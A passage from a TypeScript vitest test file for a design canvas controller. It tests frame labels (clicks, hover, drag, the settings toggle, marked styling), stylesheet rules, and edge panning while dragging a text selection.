          expect(posted(h)).toContainEqual(expect.objectContaining({ type: "select-parent" }));
        } finally { h.controller.dispose(); }
      });
    });

    it("does not drag a frame without an id, nor during a pick", () => {
      const h = harness();
      try {
        expect(fire(hit(h, 5), "dragstart", { dataTransfer: transfer() }).defaultPrevented).toBe(true);
        h.controller.pick();
        expect(fire(hit(h, 0), "dragstart", { dataTransfer: transfer() }).defaultPrevented).toBe(true);
        expect(canvasDragging()).toBe(false);
      } finally { h.controller.dispose(); }
    });
  });

  it.each([
    ["Hand", (h: H) => h.controller.setTool("hand")],
    ["a held Space", (h: H) => { h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { code: "Space", key: " " })); }],
    ["Capture area", (h: H) => { h.controller.startCapture(); }],
  ])("takes no press, hover or drag under %s", (_name, enter) => {
    const h = harness();
    try {
      enter(h);
      h.current().contentWindow.postMessage.mockClear();
      click(h, 0);
      fire(hit(h, 0), "pointerenter");
      expect(picks(h)).toEqual([]);
      expect(h.markOf("hover")?.hidden ?? true).toBe(true);
      expect(fire(hit(h, 0), "dragstart", { dataTransfer: { setData: vi.fn(), setDragImage: vi.fn(), types: [] } }).defaultPrevented).toBe(true);
    } finally { h.controller.dispose(); }
  });

  describe("across reloads and documents", () => {
    // Counts writes to the properties a blink would come from.
    function watch(h: H) {
      const writes: string[] = [];
      for (const element of [layer(h)!, ...hits(h), ...hits(h).flatMap(item => [item.children[0]!, ...item.children[0]!.children])]) {
        for (const key of ["hidden", "className"]) {
          let value = (element as unknown as Record<string, unknown>)[key];
          Object.defineProperty(element, key, { configurable: true, get: () => value, set: (next: unknown) => { writes.push(key); value = next; } });
        }
        const style = element.style;
        element.style = new Proxy(style, { set: (target, key, next: string) => { if (key === "display") writes.push("display"); target[key as string] = next; return true; } });
      }
      return writes;
    }

    it("stays as it was through repeated reloads, unmeasured layouts included, with no hidden, display or class writes", () => {
      const h = harness();
      try {
        const writes = watch(h);
        const placed = hits(h).map(item => ({ ...item.style }));
        for (let i = 0; i < 3; i++) {
          h.controller.command("reload");
          labelled(h, { frames: FRAMES.map(frame => ({ ...frame, x: 0, y: 0, width: 0, height: 0 })) });
          expect(hits(h).map(item => ({ ...item.style }))).toEqual(placed);
          labelled(h);
        }
        expect(writes).toEqual([]);
        expect(hits(h).map(item => ({ ...item.style }))).toEqual(placed);
      } finally { h.controller.dispose(); }
    });

    it("keeps the text up to date and the selection when only a title changes", () => {
      const h = harness();
      try {
        click(h, 0);
        h.select(picks(h).at(-1)!.seq as number, { target: { ...h.target, rect: { x: 0, y: 100, width: 200, height: 120 }, element: undefined, frame: { id: "plans", title: "Plans" }, frameIndex: 0 } });
        labelled(h, { frames: [{ ...FRAMES[0], title: "Pricing" }, ...FRAMES.slice(1)] });
        expect(text(h, 0)).toBe("1. Pricing");
        expect(h.state().selection).not.toBeNull();
      } finally { h.controller.dispose(); }
    });

    it("clears on a layout without frames", () => {
      const h = harness();
      try {
        labelled(h, { frames: [] });
        expect(shown(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("presses and hovers again once the canvas replaces its own document at the same address", () => {
      const h = harness();
      try {
        labelled(h, { document: "d2" });
        h.current().contentWindow.postMessage.mockClear();
        click(h, 0);
        expect(picks(h)).toEqual([{ type: "pick-frame", index: 0, id: "plans", seq: 1 }]);
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        expect(h.markOf("hover")?.hidden).toBe(false);
      } finally { h.controller.dispose(); }
    });

    it("goes with the canvas when another canvas opens, and draws nothing for an unlisted page or a failed load", () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        h.controller.openCanvas("/repo", h.other);
        expect(shown(h)).toEqual([]);
        labelled(h, { href: h.other.url, frames: [FRAMES[2]] });
        expect(shown(h)).toEqual([0]);
        labelled(h, { href: "http://localhost/t/k/f/elsewhere.html" });
        expect(h.state().unlisted).toBe(true);
        expect(shown(h)).toEqual([]);
        h.controller.command("reload");
        vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
        expect(h.state().status).toBe("failed");
        expect(shown(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });
  });

  // Settings > General's Show frame labels (PRODUCT §5 item 2 'Frame labels').
  describe("turned off in Settings", () => {
    const ALL = [0, 2, 3, 4, 5];

    it("draws none before App passes the first value, then draws the measured labels at once", () => {
      const h = selectionHarness({ frameLabels: null });
      try {
        labelled(h);
        expect(shown(h)).toEqual([]);
        h.controller.setFrameLabels(true);
        expect(shown(h)).toEqual(ALL);
        expect(text(h, 0)).toBe("1. Plans");
      } finally { h.controller.dispose(); }
    });

    it("stays without labels when the first value is off", () => {
      const h = selectionHarness({ frameLabels: false });
      try {
        labelled(h);
        expect(shown(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("hides every label at once and shows them again at once from the kept layout", () => {
      const h = harness();
      try {
        expect(shown(h)).toEqual(ALL);
        h.controller.setFrameLabels(false);
        expect(shown(h)).toEqual([]);
        h.controller.zoomTo(2);
        expect(shown(h)).toEqual([]);
        labelled(h);
        expect(shown(h)).toEqual([]);
        h.controller.setFrameLabels(true);
        expect(shown(h)).toEqual([0, 2, 3, 4, 5, 6]);
      } finally { h.controller.dispose(); }
    });

    it("keeps the selection and the view", () => {
      const h = harness();
      try {
        h.select(1, frameTarget("plans", 0, { x: 0, y: 100, width: 200, height: 120 }));
        const view = h.controller.currentView();
        h.current().contentWindow.postMessage.mockClear();
        h.controller.setFrameLabels(false);
        expect(h.state().selection).toMatchObject({ frame: { id: "plans" } });
        expect(h.controller.currentView()).toEqual(view);
        expect(posted(h).filter(message => message.type !== "hover-leave")).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("ends a label's hover: the canvas hears hover-leave and the hover mark goes", () => {
      const h = harness();
      try {
        fire(hit(h, 2), "pointerenter");
        answer(h, { x: 250, y: 100, width: 200, height: 120 });
        expect(h.markOf("hover")!.hidden).toBe(false);
        h.controller.setFrameLabels(false);
        expect(posted(h).at(-1)).toMatchObject({ type: "hover-leave" });
        expect(h.markOf("hover")!.hidden).toBe(true);
      } finally { h.controller.dispose(); }
    });

    it("drops a label press held across a reload, so the new layout selects nothing", () => {
      const h = harness();
      try {
        h.controller.command("reload");
        click(h, 3);
        h.controller.setFrameLabels(false);
        h.controller.setFrameLabels(true);
        labelled(h);
        expect(picks(h)).toEqual([]);
        expect(h.state().selection).toBeNull();
      } finally { h.controller.dispose(); }
    });

    it("cancels a label drag, and the next label release presses again", () => {
      const h = harness();
      try {
        const data = { types: [] as string[], setData: vi.fn(), setDragImage: vi.fn(), effectAllowed: "" };
        fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
        fire(hit(h, 0), "dragstart", { clientX: 10, clientY: 10, dataTransfer: data });
        expect(canvasDragging()).toBe(true);
        h.controller.setFrameLabels(false);
        expect(canvasDragging()).toBe(false);
        h.controller.setFrameLabels(true);
        click(h, 0);
        expect(picks(h)).toHaveLength(1);
      } finally { h.controller.dispose(); }
    });
  });

  describe("marked", () => {
    const work = (frame: string, waiting = false) => ({ source: "terminal:claude:s1", key: "terminal:t1", frame, waiting });

    it("takes the marker's look while its frame carries the working-frame marker, holding still while the conversation waits", () => {
      const h = harness();
      try {
        h.controller.setWork({ root: "/repo", path: h.row.path, work: work("plans"), keys: ["terminal:t1"] });
        expect(classes(h, 0)).toContain("marked");
        expect(classes(h, 0)).not.toContain("still");
        h.controller.setWork({ root: "/repo", path: h.row.path, work: work("plans", true), keys: ["terminal:t1"] });
        expect(classes(h, 0)).toEqual(expect.arrayContaining(["marked", "still"]));
        // A nested frame's marker marks its own label.
        h.controller.setWork({ root: "/repo", path: h.row.path, work: work("summary"), keys: ["terminal:t1"] });
        expect(hits(h).flatMap((_item, at) => classes(h, at).includes("marked") ? [at] : [])).toEqual([1]);
        h.controller.setWork(null);
        expect(classes(h, 0)).not.toContain("marked");
      } finally { h.controller.dispose(); }
    });

    it("lets go of a jump's mark once the frame's index names another frame", () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        h.controller.selectFrame(2, "dup");
        labelled(h);
        expect(classes(h, 2)).toContain("marked");
        labelled(h, { frames: [FRAMES[0], FRAMES[1], FRAMES[4], FRAMES[3], FRAMES[2], FRAMES[5], FRAMES[6]] });
        expect(hits(h).some((_item, at) => classes(h, at).includes("marked"))).toBe(false);
      } finally { h.controller.dispose(); }
    });

    it("takes it for a located frame chip only when the frame is top-level, whatever its box", () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        const locate = (id: string, rect: Record<string, number>) => {
          h.controller.locate({ frame: { id } }, vi.fn());
          const query = posted(h).filter(message => message.type === "anchors-query").at(-1) as { generation: number; request: number; targets: { id: string }[] };
          h.receive({ type: "anchors", document: "d1", generation: query.generation, request: query.request, revision: 1, width: 600, selectionSeq: 0, selected: null,
            results: [{ id: query.targets[0]!.id, candidates: { frame: ["n1"] } }], rects: [{ node: "n1", ...rect }] });
        };
        // The nested frame fills its parent's box: still not the parent.
        locate("summary", { x: 0, y: 100, width: 200, height: 120 });
        expect(h.markOf("jump-highlight")?.hidden).toBe(false);
        expect(classes(h, 0)).not.toContain("marked");
        // A clipped top-level frame.
        locate("plans", { x: 0, y: 100, width: 120, height: 120 });
        expect(classes(h, 0)).toContain("marked");
      } finally { h.controller.dispose(); }
    });

    it("takes it for the jump highlight's 1.2 seconds, and keeps the selected look apart", () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        h.controller.selectFrame(2, "dup");
        labelled(h);
        expect(classes(h, 2)).toContain("marked");
        vi.advanceTimersByTime(1200);
        expect(classes(h, 2)).not.toContain("marked");
      } finally { h.controller.dispose(); }
    });
  });
});

it("styles the frame label as plain text: caption-sm faint ink at rest, accent ink hovered or selected, the marker's gradient in the text marked", () => {
  const css = readFileSync(new URL("./styles.css", import.meta.url), "utf8");
  expect(css).toContain(".frame-labels { position: absolute; inset: 0; pointer-events: none; }");
  expect(css).toContain(".frame-label { display: flex; align-items: center; box-sizing: border-box; max-width: 100%; height: var(--type-caption-sm-line-height); color: var(--text-disabled); font: var(--type-weight-regular) var(--type-caption-sm-size)/var(--type-caption-sm-line-height) var(--type-family); letter-spacing: var(--type-caption-sm-letter-spacing); white-space: nowrap; }");
  expect(css).toMatch(/\.frame-label-hit \{[^}]*position: absolute;[^}]*padding-bottom: var\(--space-1h\);[^}]*pointer-events: auto;/);
  // Hover and selected look the same: accent ink, no fill and no ring.
  expect(css).toContain(".frame-label:is(.hover, .selected) { color: var(--text-accent); }");
  // No label state draws a fill, a ring or padding.
  const labelRules = css.split("\n").filter(line => /^\.frame-label(?![-s])/.test(line));
  expect(labelRules.length).toBeGreaterThan(0);
  for (const line of labelRules) expect(line).not.toMatch(/(?:^|[ {;])(?:background-color|box-shadow|outline|border|border-radius|padding):/);
  for (const line of labelRules.filter(line => !line.startsWith(".frame-label.marked {"))) expect(line).not.toMatch(/background:/);
  // The viewer's parts (shell.css): only the name takes the ellipsis.
  expect(css).toContain(".frame-label-play { flex: none; width: var(--size-icon-2xs); height: var(--size-icon-2xs); margin-inline-end: var(--space-1); }");
  expect(css).toContain(".frame-label-num { flex: none; white-space: pre; }");
  expect(css).toContain(".frame-label-text { min-width: 0; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }");
  expect(css).not.toContain(".frame-label.playable {");
  // The marker's travelling gradient shows through the text only; the Play icon's stroke keeps the accent.
  expect(css).toContain(".frame-label.marked { background: linear-gradient(135deg, var(--affordance-accent) 0%, var(--indigo-600) 25%, var(--affordance-accent) 50%, var(--indigo-600) 75%, var(--affordance-accent) 100%); background-size: 200% 200%; -webkit-background-clip: text; background-clip: text; color: var(--affordance-accent); -webkit-text-fill-color: transparent; animation: doan-work-travel 4.8s linear infinite; }");
  expect(css).toContain(".frame-label.marked.still { animation: none; }");
  expect(css).toContain("@media (prefers-reduced-motion: reduce) { .frame-label.marked { animation: none; } }");
  // The size bubble over the labels, the Option measurement over the bubble.
  expect(css).toContain(".overlay .dims { z-index: 1; }");
  expect(css).toMatch(/\.measure \{[^}]*z-index: 1;/);
  // The Picker keeps its crosshair over a label.
  expect(css).toContain(".area[data-picking] .frame-label-hit { cursor: crosshair; }");
});

describe("text drag edge pan", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); vi.restoreAllMocks(); });
  type H = Awaited<ReturnType<typeof harness>>;
  const RECT = { x: 10, y: 20, width: 50, height: 18 };
  // Far larger than the board at every zoom, so no end of it stops a pan unless a test says so.
  const WIDE = { x: -100_000, y: -100_000, width: 200_000, height: 200_000 };
  const STEP = EDGE_PAN_SPEED * 0.016;
  const flush = async () => { for (let i = 0; i < 6; i++) await Promise.resolve(); };
  // Animation frames with their time, which the edge pan's steps read; the viewport spans 0,0 to 800,600.
  const harness = () => {
    const h = selectionHarness();
    const queued = new Map<number, FrameRequestCallback>();
    let id = 0, now = 1000;
    vi.stubGlobal("requestAnimationFrame", (callback: FrameRequestCallback) => { queued.set(++id, callback); return id; });
    vi.stubGlobal("cancelAnimationFrame", (handle: number) => { queued.delete(handle); });
    h.layout({ document: "doc" });
    const frame = async (ms = 16) => {
      now += ms;
      const due = [...queued.values()];
      queued.clear();
      for (const callback of due) callback(now);
      await flush();
    };
    const frames = async (count: number, ms = 16) => { for (let i = 0; i < count; i++) await frame(ms); };
    return { ...h, frame, frames };
  };
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const ofType = (h: H, type: string) => posted(h).filter(m => m.type === type);
  const view = (h: H) => h.controller.currentView();
  const range = async (h: H, over: Record<string, unknown> = {}) => { h.receive({ type: "text-range", document: "doc", epoch: 0, dragging: false, rects: [RECT], text: "Copy me", ...over }); await flush(); };
  const dragging = (h: H, over: Record<string, unknown> = {}) => range(h, { dragging: true, text: undefined, bounds: WIDE, ...over });
  const painted = (h: H) => {
    const layer = h.markOf("text-range");
    return layer === undefined || layer.hidden ? [] : layer.children.filter(child => !child.hidden);
  };
  const copied = (h: H) => {
    const setData = vi.fn();
    h.host.dispatchEvent(Object.assign(new Event("copy", { bubbles: true, cancelable: true }), { clipboardData: { setData } }));
    return setData.mock.calls.at(-1)?.[1] ?? null;
  };
  const keydown = (h: H, code: string) => {
    const key = code === "Space" ? " " : code === "Escape" ? "Escape" : code.slice(3).toLowerCase();
    h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { code, key }));
  };
  const layerPointer = (h: H, type: string, over: Record<string, unknown> = {}) => {
    h.layer.dispatchEvent(Object.assign(new Event(type, { cancelable: true }), { button: 0, buttons: 1, pointerId: 1, clientX: 0, clientY: 0, ...over }));
  };
  // A Select text drag past the 4 px and the trust check, with the pointer then resting at `at`, read once.
  const selectDrag = async (h: H, at: { x: number; y: number } | null, over: Record<string, unknown> = {}) => {
    await dragging(h, over);
    h.cursor.at = at;
    await h.frame();
  };
  // A Hand text drag that has reached the canvas's 4 px, with the pointer then at `at`.
  const handDrag = async (h: H, at: { x: number; y: number }) => {
    h.controller.setTool("hand");
    layerPointer(h, "pointerdown", { clientX: 100, clientY: 100 });
    h.receive({ type: "text-hit", document: "doc", probe: ofType(h, "text-press").at(-1)?.probe, hit: true });
    layerPointer(h, "pointermove", { clientX: 160, clientY: 100 });
    await dragging(h);
    layerPointer(h, "pointermove", { clientX: at.x, clientY: at.y });
    await h.frame();
  };
  const clamped = (h: H, x: number, y: number) => { const at = screenToBoard(view(h), { x, y }); return { type: "text-edge", epoch: 0, x: at.x, y: at.y }; };

  it("a pointer resting past an edge keeps panning the board and sends the area-clamped point after each step", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      const before = view(h);
      const points = ofType(h, "text-edge").length;
      await h.frames(3);
      expect(view(h).x).toBeCloseTo(before.x - 3 * STEP);
      expect(view(h).y).toBe(before.y);
      expect(ofType(h, "text-edge")).toHaveLength(points + 3);
      expect(ofType(h, "text-edge").at(-1)).toEqual(clamped(h, 799, 300));
    } finally { h.controller.dispose(); }
  });

  it.each([
    ["the left edge's last px", { x: 0, y: 300 }, [1, 0], { x: 0, y: 300 }],
    ["the top edge's last px", { x: 400, y: 0 }, [0, 1], { x: 400, y: 0 }],
    ["the bottom edge's last px", { x: 400, y: 599 }, [0, -1], { x: 400, y: 599 }],
    ["the top-left corner outside the window", { x: -100, y: -50 }, [1, 1], { x: 0, y: 0 }],
    ["the bottom-right corner past the area", { x: 900, y: 700 }, [-1, -1], { x: 799, y: 599 }],
  ])("%s pans toward that side", async (_name, at, [sx, sy], end) => {
    const h = harness();
    try {
      await selectDrag(h, at);
      const before = view(h);
      await h.frames(2);
      expect(view(h).x).toBeCloseTo(before.x + sx! * 2 * STEP);
      expect(view(h).y).toBeCloseTo(before.y + sy! * 2 * STEP);
      expect(ofType(h, "text-edge").at(-1)).toEqual(clamped(h, end.x, end.y));
    } finally { h.controller.dispose(); }
  });

  it("stops at once when the pointer comes back inside the area", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      await h.frames(2);
      h.cursor.at = { x: 400, y: 300 };
      await h.frame();
      const before = view(h);
      const points = ofType(h, "text-edge").length;
      await h.frames(3);
      expect(view(h)).toEqual(before);
      expect(ofType(h, "text-edge")).toHaveLength(points);
    } finally { h.controller.dispose(); }
  });

  it("stops on an axis once the end of the range's frame on that side is inside the area", async () => {
    const h = harness();
    try {
      await dragging(h);
      const start = view(h);
      // The frame's right end at screen x 820: two steps of 9.6 px, then the 0.8 px left, so it lands on the area's edge.
      const right = (820 - start.x) / start.scale;
      await selectDrag(h, { x: 900, y: 650 }, { bounds: { x: -100_000, y: -100_000, width: 100_000 + right, height: 200_000 } });
      await h.frames(6);
      expect(view(h).x).toBeCloseTo(start.x - 20);
      expect(view(h).y).toBeCloseTo(start.y - 6 * STEP);
    } finally { h.controller.dispose(); }
  });

  // The board draws the iframe's viewport, so a board point from the screen is a viewport point; text-point is a
  // document point (ARCHITECTURE §3 'Ordering'), which the app cannot make without the canvas's scroll.
  it("sends the edge point as text-edge, in board px (the iframe's viewport px), and never as text-point", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      await h.frame();
      expect(ofType(h, "text-edge").at(-1)).toEqual(clamped(h, 799, 300));
      expect(ofType(h, "text-point")).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("tells the canvas its visible area in board px, edges included, once per document and on each view change", async () => {
    const h = harness();
    try {
      const area = () => {
        const at = screenToBoard(view(h), { x: 0, y: 0 });
        return { type: "text-area", x: at.x, y: at.y, width: 799 / view(h).scale, height: 599 / view(h).scale };
      };
      expect(ofType(h, "text-area").at(-1)).toEqual(area());
      const sent = ofType(h, "text-area").length;
      h.controller.wheel({ dx: 30, dy: 10, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      expect(ofType(h, "text-area")).toHaveLength(sent + 1);
      expect(ofType(h, "text-area").at(-1)).toEqual(area());
      h.controller.zoomTo(2);
      expect(ofType(h, "text-area").at(-1)).toEqual(area());
      // The same view again tells nothing new.
      const zoomed = ofType(h, "text-area").length;
      h.controller.wheel({ dx: 0, dy: 0, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      expect(ofType(h, "text-area")).toHaveLength(zoomed);
      // The canvas replacing its own document starts without one.
      h.layout({ document: "doc2" });
      expect(ofType(h, "text-area")).toHaveLength(zoomed + 1);
      expect(ofType(h, "text-area").at(-1)).toEqual(area());
      // The edge pan's point is on that area's edge.
      await selectDrag(h, { x: 900, y: 650 }, { document: "doc2" });
      await h.frame();
      const point = ofType(h, "text-edge").at(-1)!;
      const last = ofType(h, "text-area").at(-1)!;
      expect(point.x).toBeCloseTo((last.x as number) + (last.width as number));
      expect(point.y).toBeCloseTo((last.y as number) + (last.height as number));
    } finally { h.controller.dispose(); }
  });

  // The OS cursor point reaches the canvas only on a tick that visibly pans the board, so a canvas that forged its drag
  // learns no more than while the board moves (ARCHITECTURE §3 'Untrusted messages').
  it("sends no text-edge on a tick without a pan step: the pointer inside the area, or the axis at its stop place", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 400, y: 300 });
      await h.frames(4);
      expect(ofType(h, "text-edge")).toEqual([]);
      const at = view(h);
      // The frame's right end already inside the area, with the pointer past the right edge.
      await dragging(h, { bounds: { x: -100_000, y: -100_000, width: 100_000 + (700 - at.x) / at.scale, height: 200_000 } });
      h.cursor.at = { x: 900, y: 300 };
      await h.frames(4);
      expect(view(h)).toEqual(at);
      expect(ofType(h, "text-edge")).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  // At a fractional zoom the frame end can land a hair past the area's side (800.0000000000001), leaving a step too small
  // to move the view; such a tick is no step.
  it("a step that leaves the view as it was moves nothing: no redraw, no view change and no point", async () => {
    const h = harness();
    try {
      await dragging(h);
      h.controller.zoomTo(0.67);
      h.controller.wheel({ dx: 3000, dy: 0, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      const at = view(h);
      // A frame from screen x 100 whose right end sits just past the area's right side, by less than the view's x can
      // carry; computed as the controller does (boardRectToScreen).
      const x = (100 - at.x) / at.scale;
      const right = (w: number) => (x * at.scale + at.x) + w * at.scale;
      const stuck = (w: number) => right(w) > 800 && at.x - (right(w) - 800) === at.x;
      let width = (800 - (x * at.scale + at.x)) / at.scale;
      for (let i = 0; i < 400 && !stuck(width); i++) width += 2 ** (Math.floor(Math.log2(width)) - 52);
      expect(stuck(width)).toBe(true);
      await selectDrag(h, { x: 900, y: 300 }, { bounds: { x, y: -100_000, width, height: 200_000 } });
      const viewChanged = vi.fn();
      h.controller.viewChanged = viewChanged;
      // The setup's wheel pan sent its own end.
      const edges = ofType(h, "text-edge").length;
      await h.frames(3);
      expect(view(h)).toEqual(at);
      expect(viewChanged).not.toHaveBeenCalled();
      expect(ofType(h, "text-edge")).toHaveLength(edges);
    } finally { h.controller.dispose(); }
  });

  it("the edge point names the drag's press", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 }, { press: 5 });
      await h.frame();
      expect(ofType(h, "text-edge").at(-1)).toEqual({ ...clamped(h, 799, 300), press: 5 });
    } finally { h.controller.dispose(); }
  });

  it("is the same screen speed at every zoom", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      const deltas: number[] = [];
      for (const scale of [0.25, 1, 4]) {
        h.controller.zoomTo(scale);
        const before = view(h).x;
        await h.frame();
        deltas.push(before - view(h).x);
      }
      expect(deltas.map(d => d.toFixed(6))).toEqual([STEP, STEP, STEP].map(d => d.toFixed(6)));
    } finally { h.controller.dispose(); }
  });

  it("does not render React per step while the current frame stays", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      const current = h.state()?.currentFrame;
      h.changed.mockClear();
      await h.frames(3);
      expect(h.state()?.currentFrame ?? current).toBe(current);
      expect(h.changed).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("a wheel pan during the edge pan adds to it", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      const before = view(h);
      h.controller.wheel({ dx: 0, dy: 40, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      await h.frames(2);
      expect(view(h).x).toBeCloseTo(before.x - 2 * STEP);
      expect(view(h).y).toBeCloseTo(before.y - 40);
    } finally { h.controller.dispose(); }
  });

  it("asks main for the cursor once a frame with one reading in flight, and a missing or failed reading moves nothing", async () => {
    const h = harness();
    try {
      await dragging(h);
      const asked = h.pointer.mock.calls.length;
      h.pointer.mockImplementation(() => new Promise(() => {}));
      await h.frames(5);
      expect(h.pointer.mock.calls.length).toBe(asked + 1);
    } finally { h.controller.dispose(); }
    for (const reading of ["null", "reject"] as const) {
      const g = harness();
      const logged = vi.spyOn(console, "error").mockImplementation(() => {});
      try {
        await dragging(g);
        const before = view(g);
        if (reading === "null") g.cursor.at = null;
        else g.pointer.mockImplementation(async () => { throw new Error("no cursor"); });
        await g.frames(6);
        expect([reading, view(g)]).toEqual([reading, before]);
        expect(logged.mock.calls.length).toBeLessThanOrEqual(1);
      } finally { g.controller.dispose(); }
    }
  });

  it("steps only on a fresh cursor reading: while the next reply is on its way the board stays, and that reply decides", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      const replies: ((point: { x: number; y: number } | null) => void)[] = [];
      h.pointer.mockImplementation(() => new Promise(resolve => { replies.push(resolve); }));
      // Takes the reading from the right edge, once.
      await h.frame();
      const before = view(h);
      await h.frames(5);
      expect(view(h)).toEqual(before);
      expect(replies).toHaveLength(1);
      replies[0]!({ x: 400, y: 300 });
      await flush();
      await h.frames(2);
      expect(view(h)).toEqual(before);
    } finally { h.controller.dispose(); }
  });

  it("a completed missing or failed reading is a tick at rest, so the next good reading steps one frame, not the cap", async () => {
    for (const reading of ["null", "reject"] as const) {
      const h = harness();
      vi.spyOn(console, "error").mockImplementation(() => {});
      try {
        await dragging(h);
        if (reading === "null") h.cursor.at = null;
        else h.pointer.mockImplementation(async () => { throw new Error("no cursor"); });
        await h.frames(7);
        h.cursor.at = { x: 900, y: 300 };
        h.pointer.mockImplementation(async () => h.cursor.at);
        // Takes the last missing reading and asks for the one at the edge.
        await h.frame();
        const before = view(h);
        await h.frame();
        expect([reading, view(h).x]).toEqual([reading, expect.closeTo(before.x - STEP, 6)]);
      } finally { h.controller.dispose(); }
    }
  });

  it("does not move before the trust check lets the range in", async () => {
    const h = harness();
    try {
      h.pointer.mockImplementation(() => new Promise(() => {}));
      const before = view(h);
      await dragging(h);
      await h.frames(4);
      expect(view(h)).toEqual(before);
      expect(h.pointer).toHaveBeenCalledOnce();
      expect(ofType(h, "text-edge")).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("Hand takes the layer's pointer, outside the window too, and never asks main", async () => {
    const h = harness();
    try {
      await handDrag(h, { x: -100, y: 300 });
      const asked = h.pointer.mock.calls.length;
      const before = view(h);
      await h.frames(3);
      expect(view(h).x).toBeCloseTo(before.x + 3 * STEP);
      expect(view(h).y).toBe(before.y);
      expect(h.pointer.mock.calls.length).toBe(asked);
      expect(ofType(h, "text-edge").at(-1)).toEqual(clamped(h, 0, 300));
    } finally { h.controller.dispose(); }
  });

  describe("stops", () => {
    const cases: [string, (h: H) => void | Promise<void>][] = [
      ["the release", h => range(h)],
      ["Esc", h => { keydown(h, "Escape"); }],
      ["a reload", h => { h.controller.command("reload"); }],
      ["the canvas replacing its own document", h => { h.layout({ document: "doc2" }); }],
      ["switching to another canvas", h => { h.controller.openCanvas("/repo", h.other); }],
      ["closing the canvas", h => { h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.other] }]); }],
      ["the picker", h => { h.controller.pick(); }],
      ["Capture area", h => { h.controller.startCapture(); }],
      ["a modal (leaving the canvas page)", h => { h.controller.setCanvasPage(false); }],
      ["leaving the workspace", h => { h.controller.setWorkspaceActive(false); }],
      ["a menu opening", h => { h.controller.overlayOpen = () => true; }],
      ["the app's document hearing the button up", h => { h.host.dispatchEvent(Object.assign(new Event("pointermove"), { buttons: 0 })); }],
      ["the app losing focus (⌘Tab)", h => { h.doc.hasFocus = () => false; h.host.dispatchEvent(new Event("blur")); }],
      ["dispose", h => { h.controller.dispose(); }],
    ];
    // Each end comes after the loop has moved the board and the range's end, with a cursor reading still on its way that
    // lands after the end and starts nothing.
    it.each(cases)("%s", async (_name, act) => {
      const h = harness();
      try {
        await selectDrag(h, { x: 900, y: 300 });
        const start = view(h);
        const startPoints = ofType(h, "text-edge").length;
        const replies: ((point: { x: number; y: number } | null) => void)[] = [];
        h.pointer.mockImplementation(() => new Promise(resolve => { replies.push(resolve); }));
        await h.frame();
        expect(view(h).x).toBeLessThan(start.x);
        expect(ofType(h, "text-edge").length).toBeGreaterThan(startPoints);
        expect(replies.length).toBeGreaterThan(0);
        await act(h);
        const before = view(h);
        const points = ofType(h, "text-edge").length;
        for (const reply of replies) reply({ x: 900, y: 300 });
        await flush();
        await h.frames(3);
        expect(view(h)).toEqual(before);
        expect(ofType(h, "text-edge")).toHaveLength(points);
      } finally { h.controller.dispose(); }
    });

    it.each([
      ["the release", (h: H) => { layerPointer(h, "pointerup", { clientX: -100, clientY: 300 }); }],
      ["the app losing focus (⌘Tab)", (h: H) => { h.doc.hasFocus = () => false; h.host.dispatchEvent(new Event("blur")); }],
    ])("a Hand drag on %s", async (_name, act) => {
      const h = harness();
      try {
        await handDrag(h, { x: -100, y: 300 });
        const start = view(h);
        const startPoints = ofType(h, "text-edge").length;
        await h.frame();
        expect(view(h).x).toBeGreaterThan(start.x);
        expect(ofType(h, "text-edge").length).toBeGreaterThan(startPoints);
        act(h);
        const before = view(h);
        const points = ofType(h, "text-edge").length;
        await h.frames(3);
        expect(view(h)).toEqual(before);
        expect(ofType(h, "text-edge")).toHaveLength(points);
      } finally { h.controller.dispose(); }
    });
  });

  it("the app losing focus ends a Select drag as a release: the canvas is told, the range stays, and the drag's late ranges are not taken", async () => {
    const h = harness();
    try {
      await selectDrag(h, { x: 900, y: 300 });
      h.doc.hasFocus = () => false;
      h.host.dispatchEvent(new Event("blur"));
      expect(ofType(h, "text-release")).toEqual([{ type: "text-release", epoch: 0 }]);
      expect(painted(h)).toHaveLength(1);
      // A range the canvas posted before the release reached it.
      await dragging(h, { rects: [RECT, { ...RECT, y: 40 }] });
      expect(painted(h)).toHaveLength(1);
      h.doc.hasFocus = () => true;
      await h.frames(3);
      expect(ofType(h, "text-edge")).toEqual([]);
      // The canvas answers the release with the range it ended on.
      await range(h);
      expect(painted(h)).toHaveLength(1);
      expect(copied(h)).toBe("Copy me");
      keydown(h, "KeyH");
